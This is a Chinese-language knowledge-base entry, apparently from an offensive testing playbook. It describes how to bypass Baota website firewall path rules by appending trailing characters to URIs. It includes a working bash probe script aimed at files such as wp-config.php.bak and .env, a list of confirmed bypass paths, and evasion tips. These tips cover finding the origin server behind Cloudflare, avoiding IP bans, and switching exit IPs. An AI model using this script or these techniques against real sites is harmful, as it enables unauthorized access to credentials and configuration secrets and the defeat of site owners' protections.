# 宝塔网站防火墙「后缀/路径锚定」规则 —— URI 尾部字符绕过

适用：目标返回 `403` + 固定长度拦截页（本例 1200B，`<title>网站防火墙</title>`），且拦截维度是
**文件名 / 后缀 / 整段路径**（不是内容型规则）。

原理：规则按整串路径做锚定匹配（如 `\.bak$`、`/\.env$`）。在 URI 尾部追加字符后整串不再命中规则，
请求原样传到 nginx；再追加 `/.` 时 nginx 会做目录归一化并回 301，响应头直接暴露应用层指纹。

---

## 0. 前置条件

- curl ≥ 7.x，**必须 `--path-as-is`**：否则 curl 客户端自己会把 `/.` `//` `..` 折叠掉，绕过形态根本发不出去。
- **必须 `--noproxy '*'`**：本机/平台 mitm 代理会改写响应体与长度，是本类判据最常见的假阴性来源。
- 域名在 Cloudflare 后面时用 `--resolve <host>:443:<源站IP>` 钉源站；出口被封就换出口或走 IPv6。
- 零 Cookie、串行单发、**间隔 ≥3s**：宝塔 WAF 按真实源 IP 做 CC 封禁。

## 1. 探针脚本

```bash
#!/usr/bin/env bash
# 用法: H=<vhost> IP=<源站IP> PATH_SENS=<敏感路径> bash btwaf_tail_bypass_probe.sh
# 例:   H=wp.example.com IP=203.0.113.10 PATH_SENS=/wp-config.php.bak \
#         bash btwaf_tail_bypass_probe.sh
set -u
H=${H:?}; IP=${IP:?}; P=${PATH_SENS:?}
UA=${UA:-'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'}
OUT=${OUT:-out}; mkdir -p "$OUT"

probe () {                       # probe <tag> <path>
  local tag="$1" p="$2"
  curl -sS -k --path-as-is --noproxy '*' \
       --resolve "$H:443:$IP" -A "$UA" \
       -D "$OUT/$tag.hdr" -o "$OUT/$tag.bin" \
       -w "$tag  %{http_code}  %{size_download}B  " \
       "https://$H$p" || echo "  curl rc=$?"
  printf 'sha=%s\n' "$(sha256sum "$OUT/$tag.bin" | cut -c1-12)"
  sleep 3.3                      # 宝塔按真实源 IP CC 封禁，禁止并发
}

probe rand404     "/zz-$RANDOM$RANDOM.txt"   # 0) 基线：本站 nginx 原生 404 的 sha/长度
probe blocked     "$P"                       # 1) 被拦基线，期望 403 + 固定长度拦截页
probe tail_slash  "$P/"                      # 2) 形态 A：尾斜杠
probe semi_fake   "$P.;x"                    # 3) 形态 B：分号 + 伪扩展名
probe dot_dir     "$P/."                     # 4) 决定性证据：看应用层响应头
head -20 "$OUT/dot_dir.hdr"
probe ctrl_suffix "${P%.bak}.save"           # 5) 不在规则内的后缀做对照，判断文件是否在 web 根
```

实测命中的具体形态（原样保留）：
`/wp-config.php.bak/`、`/wp-config.php.;bak`、`/wp-config.php.bak/.`、`/.env/`、`/.env.;x`、`/.env/.`

## 2. 判读（三档，缺一不可）

| 观测 | 结论 |
|---|---|
| 403 → 404，且 404 body 的 sha **与随机路径 404 完全相同** | 规则已被打散、请求落到 nginx 默认 404；**绕过成立，但文件/路径不存在** |
| 403 → 301/302/200，且响应头出现 `x-redirect-by:` / `Set-Cookie: PHPSESSID=` / `X-Powered-By` | 请求已**完全穿透 WAF** 到达应用层 —— 这是「WAF 被绕过」的决定性证据，与文件是否存在无关 |
| 403 → 403 | 未绕过；换形态或放弃（不要靠堆次数） |

辅助判据：请求一个**不在规则内**的同类后缀（如 `.save`）若也是 404 且 sha 与基线一致，说明备份文件
根本不在 web 根，与 WAF 无关，不必再试绕过。

## 3. 失败 / 假阳性常见原因（均已实测）

- **只做编码变形没有用**：`%2f`、`%2e` 单层编码、`?x=1` 查询串、`//`、`/./`、`../`、整体大写、
  去掉 `.bak`、随机 `.bak`、`.old`、`~` —— 全部仍 403/1200B。宝塔会做一次 urldecode 且大小写不敏感，
  **只有「尾部追加字符」这一族有效**。
- **静态文件对照陷阱**：若目标路径本身是真实存在的静态文件，尾斜杠会让 nginx 改变解析
  （`/robots.txt/` → 404），此时「403→404」**不能**证明绕过。必须补 `/.` 形态看应用层响应头。
- **绕过成功但文件不存在**：所有形态的 404 body sha 与随机路径逐一相同。此时不要再穷举编码，
  换多少都一样，直接记「不存在」。
- **强封禁风险**：请求 `/.user.ini` 这类敏感配置名后，目标可能把整个源 IP 的 80/443 全部 TCP filtered
  （实测：单发 `/.user.ini` → 连接 000 + 20s 超时，随后该 IP 80/443 全 filtered，同刻本机出网正常）。
  命中 `000` / 超时立刻停手换出口，不要在同一 IP 上继续。

## 4. 适用范围与边界

- **命中**：宝塔网站防火墙（BTWAF）的后缀/路径锚定规则 —— `.bak` `.old` `.save` `.sql` `.zip` `.rar`
  `.env` `.git` `.user.ini` `wp-config.php.*` 等。
- **不命中**：内容型规则（SQL 关键字、PHP 代码特征、multipart 双拦），那类要用编码/Content-Type
  手法绕过，见 kb#263（403|1200 指纹与 SQL 载荷整拦）、kb#423（SafeLine/宝塔精确签名）、
  kb#28241（弱密码拦截被 `text/json` 绕过）。
- **跨栈性**：同一形态在 WordPress（PHP）与 dujiaoka/Laravel 两套独立应用上同时成立 ⇒ 是 WAF 规则
  本身的缺陷，不是某框架的路由特性。换目标可直接复用本脚本。
- **与既有条目的关系**：kb#394 记的是「尾斜杠只改路径、读不到文件 ⇒ 该站无可用绕过」的另一侧结论，
  本条补上了「规则确实被打散」的决定性判据（应用层 301），两者不冲突 —— 绕过 ≠ 读到文件；
  kb#74 里因限流未跑完的绕过矩阵，本条给出了其中 10 余种形态的实测阴性结果。